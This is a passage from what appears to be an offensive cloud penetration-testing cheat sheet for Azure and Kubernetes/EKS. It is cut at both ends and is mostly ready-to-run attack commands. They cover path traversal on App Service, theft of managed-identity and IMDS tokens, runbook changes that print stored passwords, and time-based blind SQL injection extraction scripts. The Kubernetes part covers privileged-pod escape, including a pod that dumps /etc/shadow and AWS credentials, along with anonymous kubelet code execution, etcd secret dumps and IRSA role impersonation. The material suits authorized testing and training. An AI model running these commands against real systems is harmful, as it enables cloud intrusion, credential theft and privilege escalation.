curl -s -H "Authorization: Bearer $TOKEN_STORAGE" -H "x-ms-version: 2021-04-10" \
  "https://<account>.blob.core.windows.net/?comp=list&restype=container" | xmllint --format -

# list blobs inside a specific container (path must include the container name)
curl -s -H "Authorization: Bearer $TOKEN_STORAGE" -H "x-ms-version: 2021-04-10" \
  "https://<account>.blob.core.windows.net/<container>?comp=list&restype=container" | xmllint --format -

# download a specific blob — just the path, no ?comp=/restype= query params at all
curl -s -H "Authorization: Bearer $TOKEN_STORAGE" -H "x-ms-version: 2021-04-10" \
  "https://<account>.blob.core.windows.net/<container>/<blob-name>" -o <local-file>
```

```powershell
# same idea in pwsh — no Connect-AzAccount, just Invoke-RestMethod with the raw token
$headers = @{ "Authorization" = "Bearer $TOKEN_STORAGE"; "x-ms-version" = "2021-04-10" }
Invoke-RestMethod -Method Get -Uri "https://<account>.blob.core.windows.net/<container>?restype=container&comp=list" -Headers $headers
Invoke-RestMethod -Method Get -Uri "https://<account>.blob.core.windows.net/<container>/<blob-name>" -Headers $headers -OutFile <local-file>
```

> Response is **XML**, not JSON — `xmllint --format -` to pretty-print, not `jq` (that's JSON-only). `yq -p xml` works too if you actually need JSON conversion.

### Black-box container enumeration (no credentials)
```bash
# Brute-force common container names — 200=public, 403=private exists, 404=not exist
for c in backup backups data files config configs dev staging prod logs scripts ssh keys secrets documents images uploads private internal archive; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://<account>.blob.core.windows.net/$c?restype=container&comp=list")
  echo "$c → $code"
done
```

---

## Azure Service Firewall Bypass — PaaS Databases

Azure PaaS services (PostgreSQL Flexible Server, Azure SQL, Storage, CosmosDB, Key Vault) each have their own network firewall, separate from NSG/VNet. A common "convenience" setting — **"Allow public access from any Azure service"** (PostgreSQL) or **"Allow Azure services and resources to access this server"** (Azure SQL) — does NOT mean "my subscription's resources only". It means **any resource inside the Azure address space**, including other tenants' Cloud Shell sessions. This is the recurring gap across this whole class of services.

> RBAC permissions ("who can do what") and Service Firewalls ("where from") are two separate control planes — teams often conflate them, assuming a network restriction is equivalent to an access control.

### PostgreSQL Flexible Server

```bash
# From own network — fails if network-restricted (times out)
psql 'postgresql://<user>:<pass>@<server>.postgres.database.azure.com:5432/<db>?sslmode=require'
```

If that hangs/fails, test from inside the Azure boundary via **Cloud Shell** (shell.azure.com) — same connection string works if "allow from any Azure service" is enabled:

```bash
psql 'postgresql://<user>:<pass>@<server>.postgres.database.azure.com:5432/<db>?sslmode=require'

\dt                       # list tables
SELECT * FROM <table>;
\q
```

### Azure SQL (MSSQL)

`sqlcmd` isn't preinstalled in Cloud Shell — pull a static Linux binary (go-sqlcmd, MS-maintained):

```bash
wget -L https://github.com/microsoft/go-sqlcmd/releases/download/v1.8.2/sqlcmd-linux-amd64.tar.bz2
tar -xvjf sqlcmd-linux-amd64.tar.bz2
chmod +x sqlcmd

./sqlcmd -S tcp:<server>.database.windows.net,1433 -d <db> -U <user> -P '<pass>'
```

Once connected:

```sql
SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE';
GO

SELECT * FROM <table>;
GO
```

> `-Q "<query>"` runs one query non-interactively and exits — useful for scripting instead of an interactive session.

Alternative client (if `sqlcmd` download isn't viable): `impacket-mssqlclient` also speaks TDS and supports SQL auth (not just NTLM):

```bash
impacket-mssqlclient <user>:'<pass>'@<server> -port 1433
```

> Same network-restriction logic applies — test from your own network first (expect timeout), then retry from Cloud Shell to confirm the Azure-boundary exception.

---

## Key Vault

SSH keys, DB passwords, certificates — everything that shouldn't be in code ends up here. Equivalent to AWS Secrets Manager + KMS combined.

```bash
az keyvault list --output table
az keyvault secret list --vault-name <vault> --output table
az keyvault secret show --vault-name <vault> --name <secret-name>
az keyvault secret download --vault-name <vault> --name <secret-name> --file /tmp/secret.txt
az keyvault key list --vault-name <vault> --output table
az keyvault certificate list --vault-name <vault> --output table
```

```powershell
Get-AzKeyVault
Get-AzKeyVaultSecret -VaultName <vault>
Get-AzKeyVaultSecret -VaultName <vault> -Name <secret> -AsPlainText
```

> Need `Key Vault Secrets User` role (RBAC) or legacy access policy.
> `ForbiddenByFirewall` = vault has network restrictions. Need to be inside Azure — use a VM, App Service, or Automation runbook running on a Hybrid Worker.

---

## App Service

PaaS web hosting. The Kudu/SCM endpoint is gold — it gives you a shell inside Azure, which means you bypass SQL firewall rules and can hit internal services. Always check for Managed Identity too.

### Enumeration
```bash
az webapp list --output table
az webapp config show --name <app> --resource-group <rg>
az webapp config appsettings list --name <app> --resource-group <rg>
az webapp config connection-string list --name <app> --resource-group <rg>
az webapp identity show --name <app> --resource-group <rg>
```

```powershell
Get-AzWebApp | Format-Table Name, ResourceGroup, DefaultHostName
Get-AzWebApp -Name <app> -ResourceGroupName <rg>
```

### Path Traversal & File Inclusion

Azure App Service runs on IIS (Windows). Path traversal uses backslash `\` not forward slash `/`.

```bash
# EasyAuth bypass
/status/../          → 200 (traversal bypasses auth check)

# File inclusion via query parameter
?status=..\web.config
?status=..\..\appsettings.json
?status=..\admin\login.aspx.cs
?status=..%5cweb.config

# Depth enumeration
?status=..\appsettings.json
?status=..\..\appsettings.json
?status=..\..\..\appsettings.json
```

**High-value target files:**
```
web.config              → connection strings, API keys, auth config
appsettings.json        → .NET Core config, secrets
appsettings.Production.json
connectionstrings.config
*.aspx.cs               → C# source code, hardcoded credentials
Global.asax.cs          → application-level config
```

> 500 error on traversal = file found but executed → switch to non-executable: `.json`, `.config`, `.cs`, `.txt`

### Kudu SCM endpoint

Built-in management console at `https://<app>.scm.azurewebsites.net`

> Website Contributor → Kudu access → shell inside Azure → SQL firewall bypass

```bash
# File system browser
https://<app>.scm.azurewebsites.net/api/vfs/

# Process list
https://<app>.scm.azurewebsites.net/api/processes/

# Debug console (RCE if accessible)
https://<app>.scm.azurewebsites.net/DebugConsole

# All environment variables
https://<app>.scm.azurewebsites.net/Env
```

```powershell
# From Kudu — connect to Azure SQL (App Service IP whitelisted in SQL firewall)
sqlcmd -S <server>.database.windows.net -d <db> -U <user> -P '<pass>' -Q "SELECT name FROM sys.tables"
```

### Deployment Credentials

```bash
# Get deployment credentials (username/password for FTP/Kudu)
az webapp deployment list-publishing-credentials --name <app> --resource-group <rg>
# Returns publishingUserName and publishingPassword — use for basic auth on Kudu
```

---

## Managed Identity + IMDS

Managed Identity = AWS EC2 Instance Profile. App Service/VM gets an identity without storing any credentials anywhere.

### How to detect Managed Identity
```bash
az webapp identity show --name <app> --resource-group <rg>
# Presence of IDENTITY_ENDPOINT and IDENTITY_HEADER in Kudu Env = Managed Identity assigned
```

### App Service (Kudu) — IDENTITY_ENDPOINT approach

```powershell
# From Kudu Debug Console → PowerShell
$resource = "https://management.azure.com/"
$url = "$($env:IDENTITY_ENDPOINT)?api-version=2019-08-01&resource=$resource"
$response = Invoke-RestMethod -Method Get -Uri $url -Headers @{ 'X-Identity-Header' = $env:IDENTITY_HEADER }
$response.access_token
```

```bash
# From Kudu bash console
curl -s "$IDENTITY_ENDPOINT?api-version=2019-08-01&resource=https://management.azure.com/" \
  -H "X-Identity-Header: $IDENTITY_HEADER"
```

### App Service (RCE/webshell) — legacy MSI_ENDPOINT approach

Older App Service identity format — same concept as `IDENTITY_ENDPOINT`/`IDENTITY_HEADER` above, different env var names. Both are the Azure equivalent of AWS EC2 IMDS (`169.254.169.254`): a local, unauthenticated-to-the-outside endpoint that hands out temporary tokens for whatever identity is bound to the compute resource — except here the endpoint address itself is only known via env vars (no fixed well-known IP like AWS), and a local secret (also only in env vars) is required to call it.

```bash
# find it — via RCE/webshell env dump
env | grep -iE "msi|identity|entra"
# MSI_ENDPOINT=http://169.254.x.x:8081/msi/token
# MSI_SECRET=<guid>
```

```bash
# request a token — ONE url, query params on it, not a second curl target
# quirk: header is X-IDENTITY-HEADER even on the legacy MSI_ENDPOINT/MSI_SECRET pair (not "Secret")
curl -s "$MSI_ENDPOINT?resource=https://management.azure.com&api-version=2019-08-01" \
  -H "X-IDENTITY-HEADER: $MSI_SECRET"
```

> Through an RCE param (e.g. `?cmd=`) that only forwards to `system()`/`exec()`, quote the whole URL — an unquoted `&` in the query string is a shell background operator and silently truncates the command before `api-version` ever reaches curl.

```json
{"statusCode":400,"message":"Unable to load the proper Managed Identity.","correlationId":"..."}
```

> This error = more than one identity is bound (system-assigned + user-assigned, or just a user-assigned one) — the endpoint can't guess which. Disambiguate with `client_id` (grep `env` for `ENTRA_CLIENT_ID` / anything GUID-shaped with CLIENT in the name):

```bash
curl -s "$MSI_ENDPOINT?resource=https://management.azure.com&api-version=2019-08-01&client_id=<guid>" \
  -H "X-IDENTITY-HEADER: $MSI_SECRET"
# → {"access_token":"...","expires_on":"...", ...}
```

### Pivot a stolen access token into an interactive pwsh session

```powershell
# AccountId is required by the cmdlet but can be any arbitrary string — it's just a local session label, the real identity is inside the JWT
$token = "<access_token>"
Connect-AzAccount -AccessToken $token -AccountId "anything"

Get-AzContext
Get-AzResource   # what does this identity see that the previous one didn't?
```

> `Connect-AzAccount -AccessToken` only accepts tokens issued for **ARM, Microsoft Graph, or Key Vault** audiences — never Storage. A token requested with `resource=https://storage.azure.com` will fail to log in (`wrong audience or resource` error). For Storage data-plane, skip `Connect-AzAccount` entirely and call the REST API directly (see [Data-plane token limitation](#data-plane-token-limitation--storage) below).

### VM / General Azure resource — IMDS approach
```bash
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Graph API token
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/"
```

### Use token to call Azure APIs
```bash
TOKEN="<access_token>"

# Enumerate accessible resources
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/<subId>/resources?api-version=2021-04-01" \
  | python3 -m json.tool

# List Key Vault secrets
curl -H "Authorization: Bearer $TOKEN" \
  "https://<vault>.vault.azure.net/secrets?api-version=7.4"

# Check token claims
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep -E "wids|oid|xms_mirid|appid"
```

---

## Automation Account

Automation runs PowerShell/Python on a schedule. The interesting stuff: runbooks (read the source for creds), credentials (names visible, values not — but you can abuse the runbook to print them), variables (unencrypted ones are readable directly with Reader access), and the RunAs Service Principal (usually has Contributor somewhere).

### Automation Account Enumeration

```bash
az automation account list --output table
az automation runbook list --automation-account-name <account> --resource-group <rg> --output table
az automation credential list --automation-account-name <account> --resource-group <rg>
az automation variable list --automation-account-name <account> --resource-group <rg>
```

```powershell
Get-AzAutomationAccount
Get-AzAutomationAccount -ResourceGroupName <rg> -Name <account>

# Runbooks
Get-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account>

# export runbook — read the source code for hardcoded creds
Export-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> -Name <runbook> -Output .

# credentials — names only, passwords not readable via API
Get-AzAutomationCredential -ResourceGroupName <rg> -AutomationAccountName <account> | Format-Table Name, CreationTime

# Variables — CRITICAL: unencrypted values are readable with Reader!
Get-AzAutomationVariable -ResourceGroupName <rg> -AutomationAccountName <account> | fl Name, Value, Description

# Certificates
Get-AzAutomationCertificate -ResourceGroupName <rg> -AutomationAccountName <account>
```

### Runbook Abuse (PrivEsc)

If you have **Contributor** or higher on the Automation Account — modify the runbook to execute code as the RunAs Service Principal.

```powershell
# read credentials from runbook (if you have Contributor)
# append to existing runbook:
$cred = Get-AutomationPSCredential -Name <credential-name>
$cred.GetNetworkCredential().UserName
$cred.GetNetworkCredential().Password

# or run commands as the RunAs SP
$Conn = Get-AutomationConnection -Name AzureRunAsConnection
Connect-AzAccount -ServicePrincipal -TenantId $Conn.TenantId -ApplicationId $Conn.ApplicationId -CertificateThumbprint $Conn.CertificateThumbprint
# SP has its own permissions — check what it can do
Get-AzRoleAssignment
Get-AzResource
```

```powershell
# update runbook content
$content = Get-Content ./Schedule-VMStartStop.ps1 -Raw
$content += "`n`$cred = Get-AutomationPSCredential -Name 'automate-default'`n`$cred.GetNetworkCredential().Password"
Set-Content ./Schedule-VMStartStop.ps1 $content

Import-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> \
  -Name <runbook> -Path ./Schedule-VMStartStop.ps1 -Type PowerShell -Force

Publish-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> -Name <runbook>

Start-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> \
  -Name <runbook> -Parameters @{Action="Start"}
```

### Automation Variables

Automation Variables come in two types:
- **Encrypted** — value not readable via API even with Reader, only accessible inside a runbook
- **Unencrypted** — anyone with Reader can read the value directly via `Get-AzAutomationVariable`

```powershell
# read all variables — if any unencrypted ones have secrets in them — JACKPOT
Get-AzAutomationVariable -ResourceGroupName <rg> -AutomationAccountName <account> | fl Name, Value, Description, Encrypted
```

---

## VM Run Command

Contributor on a VM = you can run commands on it without SSH or RDP. Doesn't matter if the firewall blocks port 22 — this goes through the Azure agent.

```bash
az vm run-command invoke \
  --resource-group <rg> \
  --name <vm-name> \
  --command-id RunShellScript \
  --scripts "id && whoami && cat /etc/passwd"

# Windows VM
az vm run-command invoke \
  --resource-group <rg> \
  --name <vm-name> \
  --command-id RunPowerShellScript \
  --scripts "whoami; Get-LocalUser; cat C:\Users\<user>\.azure\accessTokens.json"
```

```powershell
Invoke-AzVMRunCommand -ResourceGroupName <rg> -VMName <vm-name> \
  -CommandId RunShellScript -ScriptString "id && cat /home/*/.bash_history"

# Windows
Invoke-AzVMRunCommand -ResourceGroupName <rg> -VMName <vm-name> \
  -CommandId RunPowerShellScript -ScriptString "whoami; net user; Get-ChildItem C:\Users"
```

> No SSH or RDP needed — bypasses firewall/NSG completely. Does get logged in Azure Activity Log though.

---

## Azure AD Roles — What's Dangerous, What's Not

### High-Priority (Dangerous) Roles

| Role | Why It's Dangerous |
|------|-------------------|
| Global Administrator | Full control over the entire tenant |
| Privileged Role Administrator | Can assign any role including Global Admin |
| Privileged Authentication Administrator | Can reset password and MFA for ANY user including admins |
| Authentication Administrator | Can reset password and MFA for non-privileged users |
| Application Administrator | Can add credentials to any App Registration |
| Cloud Application Administrator | Same as App Administrator, no Application Proxy |
| User Access Administrator | Can assign RBAC roles on Azure resources |
| Owner (RBAC) | Full control over a resource including permission management |
| Contributor (RBAC) | Full control over a resource |

### Low-Priority (Less Interesting) Roles

| Role | Why It's Not Interesting |
|------|-------------------------|
| Directory Readers | Reads basic directory info, no sensitive data |
| Printer Technician | Manages printers only |
| Attribute Definition Reader | Reads custom attribute definitions |

> Rule of thumb: any role with "Admin", "Privileged", or "Access" in the name — always dig deeper.

### Attack Path Logic in BloodHound

```
Your user → group → owns App → add secret to App →
login as Service Principal → SP has dangerous role → profit
```

Key edges:
- `AZOwner` — full control over the object
- `AZAppAdmin` — can add credentials to an App Registration
- `AZRunsAs` — App Registration is linked to a Service Principal
- `AZPrivilegedAuthAdmin` — can reset password and MFA
- `AZGlobalAdmin` — full tenant control
- `AZAddOwner` — can add yourself as owner of an object
- `AZAddMember` — can add yourself to a group
- `AZOwns` → group → `AZHasRole` → Key Vault / Storage / etc.

---

## BloodHound (Azure AD)

```bash
# AzureHound — collect Azure AD data
./azurehound -u <user> -p <pass> list --tenant <tenantId> -o output.json

# With token
./azurehound -j "<token>" list -o output.json
```

**BloodHound methodology:**
1. Start from your own user → inspect all outbound edges
2. Check groups you're a member of — what can those groups do
3. Pre-built queries: `Shortest Path to Global Admin`, `Principals with Privileged Roles`
4. App Registrations and Service Principals — usually have way more permissions than they should
5. Build the attack chain from your user toward the highest privileges

---

## Azure Table Storage

NoSQL key-value storage. Often used for structured data — customer lists, logs, config records.

```bash
az storage table list --account-name <account> --auth-mode login --output table
az storage entity query --account-name <account> --table-name <table> --auth-mode login
az storage entity query --account-name <account> --table-name <table> \
  --filter "PartitionKey eq '<value>'" --auth-mode login
```

```powershell
$ctx = (Get-AzStorageAccount -ResourceGroupName <rg> -Name <account>).Context
Get-AzStorageTable -Context $ctx
# reading entities needs Microsoft.Azure.Cosmos.Table or REST API
```

> Custom roles with `tableServices/tables/entities/read` are easy to miss — always check the role definition with `az role definition list` when you see a non-standard role name.

---

## Azure Function App

Serverless compute — code runs on HTTP trigger. Equivalent to AWS Lambda.

### Enumeration via management API
```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Web/sites/<fn>/functions?api-version=2019-08-01" \
  | python3 -m json.tool
```

### SQL Injection — testing methodology

```bash
# Confirm the endpoint
curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "test@example.com"}'

# Test for error-based SQLi
curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"'"}'

# Time-based SQLi confirmation
# MSSQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> \
  -d '{"email": "'"'"' WAITFOR DELAY '"'"'0:0:05'"'"'--"}'

# MySQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"' sleep(5)--"}'

# PostgreSQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"'; SELECT pg_sleep(5)--"}'
```

### Time-based blind SQLi — data exfiltration (MSSQL)

```bash
#!/bin/bash
URL="https://<fn>.azurewebsites.net/api/<trigger>"
curl -s -X POST "$URL" --data '{"email": "warmup"}' > /dev/null

# Find table name length
for ((i = 1; i <= 50; i++)); do
    SECONDS=0
    curl -s -X POST "$URL" --data @<(cat <<EOF
{"email": "' IF (SELECT LEN((SELECT TOP 1 NAME FROM sysobjects WHERE xtype='U')))=$i WAITFOR DELAY '0:0:08'--"}
EOF
) > /dev/null
    if [ $SECONDS -gt 7 ]; then
        echo "Table name length: $i"
        break
    fi
done
```

```bash
#!/bin/bash
URL="https://<fn>.azurewebsites.net/api/<trigger>"
TABLE_LEN=<n>
curl -s -X POST "$URL" --data '{"email": "warmup"}' > /dev/null

found_chars=""
for ((i = 1; i <= TABLE_LEN; i++)); do
    for j in $(seq 97 122) $(seq 48 57) 95; do
        SECONDS=0
        curl -s -X POST "$URL" --data @<(cat <<EOF
{"email": "'IF ASCII(LOWER(SUBSTRING((SELECT TOP 1 NAME FROM sysobjects WHERE xtype='U'),$i,1)))=$j WAITFOR DELAY '00:00:08'--"}
EOF
) > /dev/null
        if [ $SECONDS -gt 7 ]; then
            char=$(printf "\\x$(printf '%x' $j)")
            found_chars+="$char"
            echo "Position $i: $char  →  so far: $found_chars"
            break
        fi
    done
done
echo "Table Name: $found_chars"
```

> WAITFOR delay 8s + threshold 7s — absorbs network jitter. First warmup request prevents TCP setup latency false positives.

---

# Kubernetes / EKS

## Setup — Variables Inside a Pod

```bash
export TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
export CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
export APISERVER=https://kubernetes.default.svc
export NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
```

> These files are automatically mounted in every pod.

### Who am I?
```bash
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep sub
```

---

## Kubernetes — Enumeration

### List namespaces
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces | python3 -m json.tool | grep '"name"'
```

### List pods
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/pods | python3 -m json.tool
```

### List secrets
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/secrets | python3 -m json.tool
```

### Read a specific secret
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/secrets/<secret-name> \
  | python3 -m json.tool
# Values are base64 encoded — decode: echo "<value>" | base64 -d
```

---

## Kubernetes — RBAC Enumeration

### What can I do in a namespace?
```bash
curl -s --cacert $CACERT \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$NS\"}}" \
  | python3 -m json.tool
```

### Check permissions across all namespaces
```bash
for ns in default kube-system monitoring staging production; do
  echo "=== $ns ==="
  curl -s --cacert $CACERT \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -X POST $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
    -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$ns\"}}" \
    | python3 -m json.tool | grep -E "verbs|resources"
done
```

### bind verb — privilege escalation via RoleBinding
```bash
kubectl auth can-i bind role/backup-operator -n backup

kubectl create rolebinding pwn \
  --role=backup-operator \
  --serviceaccount=<namespace>:<sa> \
  -n <target-namespace>

kubectl auth can-i --list -n <target-namespace>
```

---

## Kubernetes — CronJobs

```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/batch/v1/namespaces/<namespace>/cronjobs | python3 -m json.tool

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/batch/v1/namespaces/<namespace>/cronjobs/<name> \
  | python3 -m json.tool | grep -A5 -E "command|args|env|value|S3|bucket|AWS"
```

> If a CronJob has no `AWS_ACCESS_KEY_ID` in env and no IRSA annotation — it's using the Node IAM Role via IMDS.

---

## Privileged Pod Escape

Pod with `privileged: true` or `hostPID: true` = you're basically on the node already. `nsenter -t 1` is the fastest path out.

```bash
# check if pod is privileged
cat /proc/1/status | grep -i cap
# CapEff: 0000003fffffffff = full capabilities = privileged

# Method 1: mount host filesystem
mkdir /mnt/host
mount /dev/sda1 /mnt/host  # or /dev/xvda1, /dev/nvme0n1p1
chroot /mnt/host bash
# now you're in the host filesystem

# Method 2: nsenter (if hostPID or privileged)
nsenter -t 1 -m -u -i -n -p -- bash
# -t 1 = PID 1 (host init process)

# Method 3: via /proc if hostPID
ls /proc/1/root  # if accessible — you're on the host

# find credentials on the host after escape
cat /root/.aws/credentials
cat /var/lib/kubelet/config.yaml
find /etc/kubernetes -name "*.conf" -o -name "*.yaml" | xargs grep -l "token\|password" 2>/dev/null
```

> `nsenter -t 1` = join the namespace of PID 1 (host init/systemd). Full access to the host.

### Launch privileged pod (if you have permission to create pods)
```yaml
# evil-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: evil-pod
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: evil
    image: ubuntu
    command: ["/bin/bash", "-c", "nsenter -t 1 -m -u -i -n -p -- bash -c 'cat /etc/shadow && cat /root/.aws/credentials'"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-vol
  volumes:
  - name: host-vol
    hostPath:
      path: /
```

```bash
kubectl apply -f evil-pod.yaml
kubectl logs evil-pod
kubectl delete pod evil-pod
```

---

## Kubelet API (port 10250)

Every node runs a kubelet API on 10250. If anonymous auth is on (and it still happens), you get unauthenticated RCE in any container on that node — no kubeconfig needed.

```bash
# check if kubelet API is accessible (from another pod via internal IP)
NODE_IP=<node-internal-ip>

# List pods on node (anonymous)
curl -sk https://$NODE_IP:10250/pods | python3 -m json.tool | grep -E "name|namespace"

# Execute command in any container on the node
curl -sk -X POST "https://$NODE_IP:10250/run/<namespace>/<pod-name>/<container-name>" \
  -d "cmd=id"

curl -sk -X POST "https://$NODE_IP:10250/run/<namespace>/<pod-name>/<container-name>" \
  -d "cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token"

# with kubeletctl (if installed)
kubeletctl pods --server $NODE_IP
kubeletctl exec "id" --namespace <ns> --pod <pod> --container <container> --server $NODE_IP
```

> Anonymous kubelet access is a classic misconfiguration. If it's open — you can exec into any container on that node, including kube-system pods.

---

## hostPID / hostNetwork Abuse

```bash
# hostPID = you see all host processes
ps aux  # run after exec into a pod with hostPID

# find credentials in process args
ps aux | grep -E "password|secret|key|token"

# read env of another process (if privileged)
cat /proc/<pid>/environ | tr '\0' '\n' | grep -iE "key|secret|token|pass"

# hostNetwork = pod shares the host network stack
# can reach internal services directly
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/  # AWS IMDS
```

---

## etcd — Direct Access

etcd is the only database of the entire cluster. Direct access bypasses RBAC entirely.

> Available on self-managed / kubeadm clusters. In EKS — etcd is managed by AWS, not reachable from worker nodes.

```bash
etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get / --prefix --keys-only

etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets/ --prefix | strings | grep -iE "password|key|token|secret"
```

**Key paths:** `/registry/secrets/<ns>/<name>` · `/registry/pods/<ns>/<name>` · `/registry/clusterroles/<name>`

---

## Helm — Secret Extraction

Helm stores release state as K8s Secrets — base64-encoded, not encrypted. If you can `get secrets`, you can read every Helm release including all the values passed at deploy time (passwords, connection strings, everything).

```bash
# find Helm secrets
kubectl get secrets -A | grep helm.sh

# decode release secret
kubectl get secret <helm-release-secret> -n <namespace> -o jsonpath='{.data.release}' \
  | base64 -d | base64 -d | gzip -d 2>/dev/null | python3 -m json.tool

# or via helm cli if installed
helm list -A
helm get values <release> -n <namespace>
helm get all <release> -n <namespace>
```

> Helm values usually have: DB passwords, API keys, connection strings, certificate data — everything passed at deploy time.

---

## EKS — IMDS from Inside a Pod

```bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<Token>
aws sts get-caller-identity
```

> Credentials expire (~1h). Re-run the curl from inside the pod to get fresh ones.

---

## EKS — SSM Session on EC2 Node

```bash
# Get Instance ID from Kubernetes node info
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/nodes | python3 -m json.tool | grep "providerID"

# Or via AWS CLI
aws ec2 describe-instances --region <region> \
  --query 'Reservations[*].Instances[*].[InstanceId,PrivateIpAddress]' \
  --output table

# Open shell on Node
aws ssm start-session --target <instance-id> --region <region> --profile <profile>
```

```bash
# Install SSM plugin on Kali
curl "https://s3.amazonaws.com/session-manager-downloads/plugin/latest/ubuntu_64bit/session-manager-plugin.deb" -o /tmp/ssm-plugin.deb
sudo dpkg -i /tmp/ssm-plugin.deb
```

> SSM requires no open ports and leaves no traces in auth.log.

---

## EKS — containerd: Exec into Any Container on the Node

```bash
sudo ctr -n k8s.io containers list
sudo ctr -n k8s.io tasks list
sudo ctr -n k8s.io containers list | grep -i "postgres\|mysql\|mongo\|db"
sudo ctr -n k8s.io tasks exec --exec-id pwn <container-id> sh
sudo ctr -n k8s.io tasks exec --tty --exec-id shell <container-id> /bin/bash
```

> `-n k8s.io` is the containerd namespace for Kubernetes. After exec — run `env` first.

---

## EKS — IRSA via kubectl exec into another pod

### 1. Find pods with IRSA
```bash
kubectl exec <pod> -n <namespace> -- env | grep -E "AWS_ROLE_ARN|AWS_WEB_IDENTITY_TOKEN_FILE"
```

### 2. Read the token
```bash
kubectl exec <pod> -n <namespace> -- cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token
```

### 3. Assume the role from attacker machine
```bash
aws sts assume-role-with-web-identity \
  --role-arn <AWS_ROLE_ARN> \
  --role-session-name pentest \
  --web-identity-token <token> \
  --region <region>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<SessionToken>

aws sts get-caller-identity
```

---

## EKS — IRSA Pod Impersonation via serviceAccountName (no exec needed)

Kubernetes RBAC has no built-in verb that gates *which* `serviceAccountName` a pod you create is allowed to use. `create pods` in a namespace is functionally equivalent to `sts:AssumeRole` on every IAM role mapped (via IRSA annotation) to every service account in that namespace — no `exec` into an existing pod required. Only an admission controller (PSP legacy, OPA Gatekeeper, Kyverno `restrict-service-account`-style policy) closes this gap, and most clusters don't have one configured.

> AWS has an explicit control for this exact class of problem — `iam:PassRole`. Kubernetes RBAC has no equivalent by default. That asymmetry is the whole vulnerability.

### 1. Find IRSA-mapped service accounts across all namespaces
```bash
kubectl get serviceaccounts -A -o json \
  | jq '.items[] | select(.metadata.annotations."eks.amazonaws.com/role-arn") |
        {ns: .metadata.namespace, sa: .metadata.name, role: .metadata.annotations."eks.amazonaws.com/role-arn"}'
```

### 2. Confirm you can create pods in the target namespace (exec not required)
```bash
kubectl auth can-i create pods -n <namespace>
kubectl auth can-i create pods --all-namespaces
```

### 3. Deploy a pod that impersonates the target SA
```yaml
# impersonate-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: pwn-irsa
  namespace: <namespace>
spec:
  serviceAccountName: <target-sa>   # no RBAC check on this field by default
  containers:
  - name: pwn
    image: amazon/aws-cli
    command: ["sleep", "3600"]
```
```bash
kubectl apply -f impersonate-pod.yaml
